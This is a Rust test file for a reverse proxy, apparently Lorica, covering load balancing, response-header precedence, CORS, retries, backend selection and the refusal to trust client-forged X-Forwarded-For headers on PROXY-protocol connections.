    for seed in 0..1_000 {
        assert_eq!(
            select_once(&LoadBalancing::P2c, &backends, &connections, seed),
            0,
            "seed {seed}"
        );
    }
    for _ in 0..9 {
        connections.increment("10.0.0.1:80");
    }
    for seed in 0..1_000 {
        assert_eq!(
            select_once(&LoadBalancing::P2c, &backends, &connections, seed),
            1,
            "seed {seed}: the lighter weight wins once it is the lighter load"
        );
    }
}

#[test]
fn p2c_draws_two_distinct_candidates_so_the_most_loaded_never_wins() {
    // Three candidates with distinct loads: the most loaded loses to any
    // other draw, so it could only win if both draws were itself.
    let backends = [
        weighted("b1", "10.0.0.1:80", 1000),
        weighted("b2", "10.0.0.2:80", 1),
        weighted("b3", "10.0.0.3:80", 1),
    ];
    let connections = BackendConnections::new();
    for _ in 0..3 {
        connections.increment("10.0.0.1:80");
    }
    connections.increment("10.0.0.2:80");
    let mut counts = [0usize; 3];
    for seed in 0..10_000 {
        counts[select_once(&LoadBalancing::P2c, &backends, &connections, seed)] += 1;
    }
    assert_eq!(counts[0], 0, "{counts:?}");
    assert!(counts[1] > 0 && counts[2] > 0, "{counts:?}");
}

#[test]
fn p2c_with_one_candidate_is_that_candidate_and_a_seed_replays() {
    let one = [make_backend("b1", "10.0.0.1:80")];
    let connections = BackendConnections::new();
    for seed in [0, 1, u64::MAX] {
        assert_eq!(
            select_once(&LoadBalancing::P2c, &one, &connections, seed),
            0
        );
    }
    let backends = [
        weighted("b1", "10.0.0.1:80", 2),
        weighted("b2", "10.0.0.2:80", 3),
        weighted("b3", "10.0.0.3:80", 5),
    ];
    connections.increment("10.0.0.2:80");
    for seed in 0..256 {
        assert_eq!(
            select_once(&LoadBalancing::P2c, &backends, &connections, seed),
            select_once(&LoadBalancing::P2c, &backends, &connections, seed),
            "seed {seed}"
        );
    }
}

// ---- Response header precedence ----

/// Every value `assembled` carries under `name`, compared as header
/// names are.
fn assembled_values<'a>(assembled: &[(&'a str, &'a str)], name: &str) -> Vec<&'a str> {
    assembled
        .iter()
        .filter(|(n, _)| n.eq_ignore_ascii_case(name))
        .map(|(_, v)| *v)
        .collect()
}

#[test]
fn an_operator_header_beats_every_builtin_preset_header_of_the_same_name() {
    for preset in builtin_security_presets() {
        for name in preset.headers.keys() {
            // The operator spells the name in another case than the
            // preset: names compare case-insensitively.
            let operator: HashMap<String, String> =
                HashMap::from([(name.to_ascii_lowercase(), "operator".to_string())]);
            let assembled = assemble_response_headers(Some(&preset.headers), &[], &operator, &[]);
            assert_eq!(
                assembled_values(&assembled, name),
                vec!["operator"],
                "preset {} header {name}",
                preset.name
            );
            for (other, value) in preset.headers.iter().filter(|(n, _)| *n != name) {
                assert_eq!(
                    assembled_values(&assembled, other),
                    vec![value.as_str()],
                    "preset {} keeps {other} the operator does not set",
                    preset.name
                );
            }
        }
    }
}

#[test]
fn an_operator_header_beats_the_cors_answer_and_cors_beats_the_preset() {
    let preset: HashMap<String, String> = HashMap::from([(
        "Access-Control-Allow-Origin".to_string(),
        "https://preset.example.com".to_string(),
    )]);
    let cors = [
        ("Access-Control-Allow-Origin".to_string(), "*".to_string()),
        (
            "Access-Control-Allow-Methods".to_string(),
            "GET, POST".to_string(),
        ),
    ];
    let no_operator_header = HashMap::new();
    let assembled = assemble_response_headers(Some(&preset), &cors, &no_operator_header, &[]);
    assert_eq!(
        assembled_values(&assembled, "access-control-allow-origin"),
        vec!["*"]
    );

    let operator: HashMap<String, String> = HashMap::from([(
        "ACCESS-CONTROL-ALLOW-ORIGIN".to_string(),
        "https://operator.example.com".to_string(),
    )]);
    let assembled = assemble_response_headers(Some(&preset), &cors, &operator, &[]);
    assert_eq!(
        assembled_values(&assembled, "access-control-allow-origin"),
        vec!["https://operator.example.com"]
    );
    assert_eq!(
        assembled_values(&assembled, "access-control-allow-methods"),
        vec!["GET, POST"],
        "a CORS header the operator does not name is kept"
    );
}

#[test]
fn the_rate_limit_headers_beat_an_operator_header_of_the_same_name() {
    let operator: HashMap<String, String> =
        HashMap::from([("x-ratelimit-limit".to_string(), "999".to_string())]);
    let rate_limit = [("X-RateLimit-Limit".to_string(), "10".to_string())];
    let assembled = assemble_response_headers(None, &[], &operator, &rate_limit);
    assert_eq!(
        assembled_values(&assembled, "X-RateLimit-Limit"),
        vec!["10"]
    );
    assert_eq!(assembled.len(), 1);
}

// ---- Story 12.8: the client address of a PROXY-protocol connection ----

mod proxy_protocol_client_address {
    use super::super::filters::forwarded_for_trusted_from;
    use super::*;
    use lorica_core::protocols::l4::stream::Stream as L4Stream;
    use lorica_core::protocols::{GetSocketDigest, ProxiedFrom, SocketDigest};
    use std::net::{IpAddr, SocketAddr};
    use std::os::unix::io::AsRawFd;
    use tokio::io::AsyncWriteExt;

    /// The address a balancer's header carries in these tests.
    const CARRIED: &str = "203.0.113.7";
    /// What the client writes in its own `X-Forwarded-For`.
    const FORGED: &str = "198.51.100.9";

    /// An HTTP/1 session over a real loopback socket, whose digest is
    /// the one the PROXY accept path would have installed: proxied from
    /// the loopback peer with `carried` as the client, or the plain
    /// socket digest when `carried` is `None`. The client half is
    /// returned so the socket stays open.
    async fn session(carried: Option<&str>, request: &str) -> (Session, tokio::net::TcpStream) {
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0")
            .await
            .expect("test setup: bind");
        let mut client = tokio::net::TcpStream::connect(listener.local_addr().expect("addr"))
            .await
            .expect("test setup: connect");
        let (server, peer) = listener.accept().await.expect("test setup: accept");
        let mut stream = L4Stream::from(server);
        if let Some(carried) = carried {
            let source = SocketAddr::new(carried.parse().expect("literal"), 40000);
            let destination: SocketAddr = "192.0.2.1:443".parse().expect("literal");
            let from = ProxiedFrom {
                peer,
                local: None,
                version: lorica_core::protocols::proxy_protocol::Version::V2,
            };
            let digest = SocketDigest::proxied(stream.as_raw_fd(), source, destination, from);
            stream.set_socket_digest(digest);
        } else {
            let digest = SocketDigest::from_raw_fd(stream.as_raw_fd());
            stream.set_socket_digest(digest);
        }
        client
            .write_all(request.as_bytes())
            .await
            .expect("test setup: write");
        let mut session = Session::new_h1(Box::new(stream));
        assert!(session
            .downstream_session
            .read_request()
            .await
            .expect("test setup: a request"));
        (session, client)
    }

    fn get_with_forged_xff() -> String {
        format!("GET / HTTP/1.1\r\nHost: example.com\r\nX-Forwarded-For: {FORGED}\r\n\r\n")
    }

    fn proxy(trusted_proxies: &[&str]) -> (LoricaProxy, ProxyConfig) {
        let config = ProxyConfig::from_store(
            vec![],
            vec![],
            vec![],
            vec![],
            ProxyConfigGlobals {
                trusted_proxy_cidrs: trusted_proxies.iter().map(|e| (*e).to_string()).collect(),
                ..ProxyConfigGlobals::default()
            },
        );
        let proxy = LoricaProxy::new(
            Arc::new(ArcSwap::from_pointee(config.clone())),
            Arc::new(LogBuffer::new(8)),
            Arc::new(AtomicU64::new(0)),
            Arc::new(SlaCollector::new()),
        );
        (proxy, config)
    }

    fn nets(entries: &[&str]) -> Vec<ipnet::IpNet> {
        entries
            .iter()
            .map(|e| e.parse().expect("literal"))
            .collect()
    }

    #[test]
    fn the_forwarded_for_rule_never_reads_the_header_on_a_proxied_connection() {
        let loopback: IpAddr = "127.0.0.1".parse().expect("literal");
        let carried: IpAddr = CARRIED.parse().expect("literal");
        let trusted = nets(&["127.0.0.0/8", "203.0.113.0/24"]);
        // Direct: today's rule on the socket peer.
        assert!(forwarded_for_trusted_from(Some(loopback), false, &trusted));
        assert!(!forwarded_for_trusted_from(Some(loopback), false, &[]));
        assert!(!forwarded_for_trusted_from(None, false, &trusted));
        // Proxied: never, even when the carried address is itself trusted.
        assert!(!forwarded_for_trusted_from(Some(carried), true, &trusted));
        // An IPv4-mapped peer is the IPv4 address it carries.
        let mapped: IpAddr = "::ffff:127.0.0.1".parse().expect("literal");
        assert!(forwarded_for_trusted_from(Some(mapped), false, &trusted));
        assert!(!forwarded_for_trusted_from(Some(mapped), true, &trusted));
    }

    fn get_with_forged_xff_and_proto() -> String {
        format!(
            "GET / HTTP/1.1\r\nHost: example.com\r\nX-Forwarded-For: {FORGED}\r\n\
             X-Forwarded-Proto: https\r\n\r\n"
        )
    }

    #[tokio::test]
    async fn a_proxied_connection_ignores_forwarded_for_and_forwarded_proto() {
        // Both headers go through the one rule: with the balancer and
        // the carried address both in `trusted_proxies`, neither the
        // forged client nor the claimed scheme is believed.
        let (proxy, config) = proxy(&["127.0.0.0/8", "203.0.113.0/24"]);
        let (session, _client) = session(Some(CARRIED), &get_with_forged_xff_and_proto()).await;
        let mut ctx = proxy.new_ctx();
        let resolved = proxy.resolve_client_ip(&session, &mut ctx, &config);
        assert_eq!(resolved.as_deref(), Some(CARRIED));
        assert!(!ctx.is_xff);
        assert_eq!(ctx.forwarded_proto, None);
    }

    #[tokio::test]
    async fn a_direct_trusted_peer_reports_the_client_and_the_scheme() {
        // The same request on a direct connection from the trusted
        // loopback peer: both headers are read, the client from the
        // right of `X-Forwarded-For`.
        let (proxy, config) = proxy(&["127.0.0.0/8"]);
        let (session, _client) = session(None, &get_with_forged_xff_and_proto()).await;
        let mut ctx = proxy.new_ctx();
        let resolved = proxy.resolve_client_ip(&session, &mut ctx, &config);
        assert_eq!(resolved.as_deref(), Some(FORGED));
        assert!(ctx.is_xff);
        assert_eq!(ctx.forwarded_proto, Some("https"));
    }

    #[tokio::test]
    async fn a_proxied_plain_http_request_reaches_the_backend_as_http() {
        // The scheme a client claims on a PROXY connection is not sent
        // upstream: the connection is plain HTTP, and so is the header.
        let (proxy, config) = proxy(&["127.0.0.0/8", "203.0.113.0/24"]);
        let (mut session, _client) = session(Some(CARRIED), &get_with_forged_xff_and_proto()).await;
        let mut ctx = proxy.new_ctx();
        proxy.resolve_client_ip(&session, &mut ctx, &config);
        ctx.route_snapshot = Some(Arc::new(make_route("r-pp", "example.com", "/", true)));
        let mut upstream =
            lorica_http::RequestHeader::build("GET", b"/", None).expect("test setup: header");
        proxy
            .upstream_request_filter(&mut session, &mut upstream, &mut ctx)
            .await
            .expect("the filter runs");
        let header = |name: &str| {
            upstream
                .headers
                .get(name)
                .and_then(|v| v.to_str().ok())
                .map(str::to_string)
        };
        assert_eq!(header("x-forwarded-proto").as_deref(), Some("http"));
        assert_eq!(header("x-real-ip").as_deref(), Some(CARRIED));
    }

    #[tokio::test]
    async fn a_proxied_client_is_resolved_from_the_header_and_its_forwarded_for_is_ignored() {
        // AC #3 and IV2's second half: the carried address is in
        // `trusted_proxies`, and the balancer's loopback address too;
        // the client's forged header still names nobody.
        let (proxy, config) = proxy(&["127.0.0.0/8", "203.0.113.0/24"]);
        let (session, _client) = session(Some(CARRIED), &get_with_forged_xff()).await;
        let mut ctx = proxy.new_ctx();
        let resolved = proxy.resolve_client_ip(&session, &mut ctx, &config);
        assert_eq!(resolved.as_deref(), Some(CARRIED));
        assert_eq!(ctx.client_ip.as_deref(), Some(CARRIED));
        assert_eq!(ctx.client_ip_addr, Some(CARRIED.parse().expect("literal")));
        assert!(!ctx.is_xff);
        assert_eq!(ctx.xff_proxy_ip, None);
    }

    #[tokio::test]
    async fn a_trusted_socket_peer_without_a_carried_address_keeps_todays_forwarded_for_rule() {
        // A balancer's `LOCAL` header, or none under `optional`, leaves
        // the plain socket digest: the loopback peer is in
        // `trusted_proxies`, so its header is read as before.
        let (proxy, config) = proxy(&["127.0.0.0/8"]);
        let (session, _client) = session(None, &get_with_forged_xff()).await;
        let mut ctx = proxy.new_ctx();
        let resolved = proxy.resolve_client_ip(&session, &mut ctx, &config);
        assert_eq!(resolved.as_deref(), Some(FORGED));
        assert!(ctx.is_xff);
        assert_eq!(ctx.xff_proxy_ip.as_deref(), Some("127.0.0.1"));
    }

    #[tokio::test]
    async fn upstream_headers_name_the_carried_client_after_what_the_client_sent() {
        // D-g, Resolved 4: `X-Real-IP` is the client address and Lorica
        // appends it to the client's own `X-Forwarded-For`, as on a
        // direct connection; the entry Lorica vouches for is the last.
        let (proxy, _config) = proxy(&["127.0.0.0/8"]);
        let (mut session, _client) = session(Some(CARRIED), &get_with_forged_xff()).await;
        let mut ctx = proxy.new_ctx();
        ctx.route_snapshot = Some(Arc::new(make_route("r-pp", "example.com", "/", true)));
        let mut upstream =
            lorica_http::RequestHeader::build("GET", b"/", None).expect("test setup: header");
        proxy
            .upstream_request_filter(&mut session, &mut upstream, &mut ctx)
            .await
            .expect("the filter runs");
        let header = |name: &str| {
            upstream
                .headers
                .get(name)
                .and_then(|v| v.to_str().ok())
                .map(str::to_string)
        };
        assert_eq!(header("x-real-ip").as_deref(), Some(CARRIED));
        assert_eq!(
            header("x-forwarded-for"),
            Some(format!("{FORGED}, {CARRIED}"))
        );
    }

    #[tokio::test]
    async fn purge_is_refused_for_a_proxied_client_behind_a_loopback_peer() {
        // `is_purge` judges the client address: the balancer on
        // loopback, in `trusted_proxies` too, does not lend its standing
        // to the client it carries. The same loopback peer without a
        // carried address still may purge.
        let (proxy, _config) = proxy(&["127.0.0.0/8"]);
        let purge = "PURGE /cached HTTP/1.1\r\nHost: example.com\r\n\r\n";
        let (proxied, _client) = session(Some(CARRIED), purge).await;
        let ctx = proxy.new_ctx();
        assert!(!proxy.is_purge(&proxied, &ctx));
        let (direct, _client) = session(None, purge).await;
        assert!(proxy.is_purge(&direct, &ctx));
    }
}

/// Route stages driven through the `ProxyHttp` hooks on a real HTTP/1
/// session, for the decisions a pure helper cannot show on its own:
/// where the mirror is set up in `request_filter`, the headers
/// `response_filter` writes, and what the retry hooks hand the proxy.
mod route_stage_hooks {
    use super::*;
    use lorica_core::protocols::l4::stream::Stream as L4Stream;
    use lorica_core::protocols::{GetSocketDigest, SocketDigest};
    use std::os::unix::io::AsRawFd;
    use tokio::io::AsyncWriteExt;

    /// An HTTP/1 session reading `request` over a loopback socket. The
    /// client half is returned so the socket stays open.
    async fn open_session(request: &str) -> (Session, tokio::net::TcpStream) {
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0")
            .await
            .expect("test setup: bind");
        let mut client = tokio::net::TcpStream::connect(listener.local_addr().expect("addr"))
            .await
            .expect("test setup: connect");
        let (server, _peer) = listener.accept().await.expect("test setup: accept");
        let mut stream = L4Stream::from(server);
        let digest = SocketDigest::from_raw_fd(stream.as_raw_fd());
        stream.set_socket_digest(digest);
        client
            .write_all(request.as_bytes())
            .await
            .expect("test setup: write");
        let mut session = Session::new_h1(Box::new(stream));
        assert!(session
            .downstream_session
            .read_request()
            .await
            .expect("test setup: a request"));
        (session, client)
    }

    /// A proxy serving `routes`, each linked to the first of `backends`.
    fn proxy(routes: Vec<Route>, backends: Vec<Backend>) -> LoricaProxy {
        let links = match backends.first() {
            Some(first) => routes
                .iter()
                .map(|r| (r.id.clone(), first.id.clone()))
                .collect(),
            None => vec![],
        };
        let config = ProxyConfig::from_store(
            routes,
            backends,
            vec![],
            links,
            ProxyConfigGlobals::default(),
        );
        LoricaProxy::new(
            Arc::new(ArcSwap::from_pointee(config)),
            Arc::new(LogBuffer::new(8)),
            Arc::new(AtomicU64::new(0)),
            Arc::new(SlaCollector::new()),
        )
    }

    fn mirrored_route(ip_denylist: &[&str]) -> Route {
        let mut route = make_route("r-mirror", "mirror.example.com", "/", true);
        route.mirror = Some(MirrorConfig {
            backend_ids: vec!["b-shadow".into()],
            sample_percent: 100,
            timeout_ms: 1_000,
            max_body_bytes: 1_024,
        });
        route.ip_denylist = ip_denylist.iter().map(|e| (*e).to_string()).collect();
        route
    }

    const POST_WITH_BODY: &str =
        "POST /submit HTTP/1.1\r\nHost: mirror.example.com\r\nContent-Length: 5\r\n\r\nhello";

    #[tokio::test]
    async fn a_request_the_route_refuses_sets_no_mirror_up() {
        // Control: the same request on a route that lets it through
        // has its mirror armed, so the assertion below is not vacuous.
        let backends = vec![
            make_backend("b-primary", "127.0.0.1:1"),
            make_backend("b-shadow", "127.0.0.1:2"),
        ];
        let open = proxy(vec![mirrored_route(&[])], backends.clone());
        let (mut session, _client) = open_session(POST_WITH_BODY).await;
        let mut ctx = open.new_ctx();
        let answered = open
            .request_filter(&mut session, &mut ctx)
            .await
            .expect("the filter runs");
        assert!(!answered, "an allowed request is proxied");
        assert!(ctx.mirror_pending.is_some(), "its mirror is armed");

        // The IP denylist refuses every client: no mirror copy.
        let denied = proxy(vec![mirrored_route(&["0.0.0.0/0", "::/0"])], backends);
        let (mut session, _client) = open_session(POST_WITH_BODY).await;
        let mut ctx = denied.new_ctx();
        let answered = denied
            .request_filter(&mut session, &mut ctx)
            .await
            .expect("the filter runs");
        assert!(answered, "the denylist answers the request");
        assert!(
            ctx.mirror_pending.is_none(),
            "a refused request must not arm the mirror"
        );
    }

    async fn response_headers(
        allowed_origins: &[&str],
        request_origin: Option<&str>,
        upstream_vary: Option<&str>,
    ) -> lorica_http::ResponseHeader {
        let origin = request_origin
            .map(|o| format!("Origin: {o}\r\n"))
            .unwrap_or_default();
        let request = format!("GET / HTTP/1.1\r\nHost: cors.example.com\r\n{origin}\r\n");
        let (mut session, _client) = open_session(&request).await;
        let mut route = make_route("r-cors", "cors.example.com", "/", true);
        route.security_headers = "none".into();
        route.cors_allowed_origins = allowed_origins.iter().map(|o| (*o).to_string()).collect();
        let proxy = proxy(vec![], vec![]);
        let mut ctx = proxy.new_ctx();
        ctx.route_snapshot = Some(Arc::new(route));
        let mut response =
            lorica_http::ResponseHeader::build(200, None).expect("test setup: header");
        if let Some(vary) = upstream_vary {
            response
                .insert_header("Vary", vary)
                .expect("test setup: vary");
        }
        proxy
            .response_filter(&mut session, &mut response, &mut ctx)
            .await
            .expect("the filter runs");
        response
    }

    fn header_values(response: &lorica_http::ResponseHeader, name: &str) -> Vec<String> {
        response
            .headers
            .get_all(name)
            .iter()
            .filter_map(|v| v.to_str().ok().map(str::to_string))
            .collect()
    }

    #[tokio::test]
    async fn cors_echoes_the_listed_origin_and_varies_on_it() {
        let allowed = ["https://a.example.com", "https://b.example.com"];
        let response = response_headers(&allowed, Some("https://b.example.com"), None).await;
        assert_eq!(
            header_values(&response, "access-control-allow-origin"),
            vec!["https://b.example.com"],
            "one origin, the request's own, never the list"
        );
        assert_eq!(header_values(&response, "vary"), vec!["Origin"]);
    }

    #[tokio::test]
    async fn cors_answers_an_unlisted_origin_with_no_allow_origin() {
        let allowed = ["https://a.example.com", "https://b.example.com"];
        let response = response_headers(&allowed, Some("https://evil.example.net"), None).await;
        assert!(header_values(&response, "access-control-allow-origin").is_empty());
        assert_eq!(header_values(&response, "vary"), vec!["Origin"]);
        let response = response_headers(&allowed, None, None).await;
        assert!(header_values(&response, "access-control-allow-origin").is_empty());
    }

    #[tokio::test]
    async fn cors_wildcard_answers_star_without_varying() {
        let response = response_headers(&["*"], Some("https://any.example.com"), None).await;
        assert_eq!(
            header_values(&response, "access-control-allow-origin"),
            vec!["*"]
        );
        assert!(header_values(&response, "vary").is_empty());
    }

    #[tokio::test]
    async fn cors_adds_origin_to_the_upstream_vary_once() {
        let allowed = ["https://a.example.com"];
        let response = response_headers(
            &allowed,
            Some("https://a.example.com"),
            Some("Accept-Encoding"),
        )
        .await;
        assert_eq!(
            header_values(&response, "vary"),
            vec!["Accept-Encoding", "Origin"]
        );
        let response =
            response_headers(&allowed, Some("https://a.example.com"), Some("origin")).await;
        assert_eq!(header_values(&response, "vary"), vec!["origin"]);
    }

    #[tokio::test]
    async fn the_client_receives_the_operator_header_over_the_preset_and_cors() {
        let preset = builtin_security_presets()
            .into_iter()
            .find(|p| p.name == "moderate")
            .expect("the default preset is built in");
        let overridden = preset
            .headers
            .keys()
            .next()
            .expect("the default preset sets headers")
            .clone();
        let mut route = make_route("r-headers", "headers.example.com", "/", true);
        assert_eq!(route.security_headers, preset.name);
        route.cors_allowed_origins = vec!["*".into()];
        route.response_headers = HashMap::from([
            (overridden.to_ascii_uppercase(), "operator".to_string()),
            (
                "access-control-allow-origin".to_string(),
                "https://app.example.com".to_string(),
            ),
        ]);
        let request = "GET / HTTP/1.1\r\nHost: headers.example.com\r\n\r\n";
        let (mut session, _client) = open_session(request).await;
        let proxy = proxy(vec![], vec![]);
        let mut ctx = proxy.new_ctx();
        ctx.route_snapshot = Some(Arc::new(route));
        let mut response =
            lorica_http::ResponseHeader::build(200, None).expect("test setup: header");
        proxy
            .response_filter(&mut session, &mut response, &mut ctx)
            .await
            .expect("the filter runs");

        assert_eq!(header_values(&response, &overridden), vec!["operator"]);
        for (name, value) in preset.headers.iter().filter(|(n, _)| **n != overridden) {
            assert_eq!(
                header_values(&response, name),
                vec![value.clone()],
                "the preset still sets {name}"
            );
        }
        assert_eq!(
            header_values(&response, "access-control-allow-origin"),
            vec!["https://app.example.com"]
        );
    }

    #[tokio::test]
    async fn the_retry_hooks_follow_the_route_budget() {
        let mut route = make_route("r-retry", "retry.example.com", "/", true);
        route.retry_on_methods = vec!["GET".into()];
        let proxy = proxy(vec![], vec![]);
        let peer = HttpPeer::new("127.0.0.1:1", false, String::new()).expect("literal");

        for (retries, method, attempts, connect_retried) in [
            // 0: one attempt, and a failed connect is final.
            (Some(0), "GET", Some(1), false),
            // 2 retries on a listed method: three attempts, connect retried.
            (Some(2), "GET", Some(3), true),
            // An unlisted method: one attempt, connect final.
            (Some(2), "POST", Some(1), false),
            // Unset: the proxy's own default, connect final as before.
            (None, "GET", None, false),
        ] {
            route.retry_attempts = retries;
            let request = format!("{method} / HTTP/1.1\r\nHost: retry.example.com\r\n\r\n");
            let (mut session, _client) = open_session(&request).await;
            let mut ctx = proxy.new_ctx();
            ctx.route_snapshot = Some(Arc::new(route.clone()));
            assert_eq!(
                proxy.max_request_retries(&session, &ctx),
                attempts,
                "{retries:?} retries, {method}"
            );
            let e = proxy.fail_to_connect(
                &mut session,
                &peer,
                &mut ctx,
                Error::new(ErrorType::ConnectRefused),
            );
            assert_eq!(e.retry(), connect_retried, "{retries:?} retries, {method}");
        }
    }

    /// The backend ids `request_filter` picked for `request` on a route
    /// with a header rule sending `X-Version: beta` to `b-header` and a
    /// path rule sending `/api` to `b-path`.
    async fn selected_backends(request: &str) -> Option<Vec<String>> {
        let mut route = make_route("r-select", "select.example.com", "/", true);
        route.header_rules = vec![HeaderRule {
            header_name: "X-Version".into(),
            value: "beta".into(),
            backend_ids: vec!["b-header".into()],
            ..HeaderRule::default()
        }];
        route.path_rules = vec![PathRule {
            path: "/api".into(),
            backend_ids: Some(vec!["b-path".into()]),
            ..PathRule::default()
        }];
        let backends = vec![
            make_backend("b-default", "127.0.0.1:1"),
            make_backend("b-header", "127.0.0.1:2"),
            make_backend("b-path", "127.0.0.1:3"),
        ];
        let proxy = proxy(vec![route], backends);
        let (mut session, _client) = open_session(request).await;
        let mut ctx = proxy.new_ctx();
        let answered = proxy
            .request_filter(&mut session, &mut ctx)
            .await
            .expect("the filter runs");
        assert!(!answered, "the request is proxied");
        ctx.matched_backends
            .map(|backends| backends.into_iter().map(|b| b.id).collect())
    }

    #[tokio::test]
    async fn a_path_rule_with_backends_replaces_the_pool_a_header_rule_chose() {
        let header_and_path =
            "GET /api/x HTTP/1.1\r\nHost: select.example.com\r\nX-Version: beta\r\n\r\n";
        assert_eq!(
            selected_backends(header_and_path).await,
            Some(vec!["b-path".to_string()])
        );
        // Controls: each rule on its own picks its pool, so the answer
        // above is the order, not a rule that never matched.
        let header_only =
            "GET /other HTTP/1.1\r\nHost: select.example.com\r\nX-Version: beta\r\n\r\n";
        assert_eq!(
            selected_backends(header_only).await,
            Some(vec!["b-header".to_string()])
        );
        let path_only = "GET /api/x HTTP/1.1\r\nHost: select.example.com\r\n\r\n";
        assert_eq!(
            selected_backends(path_only).await,
            Some(vec!["b-path".to_string()])
        );
    }
}
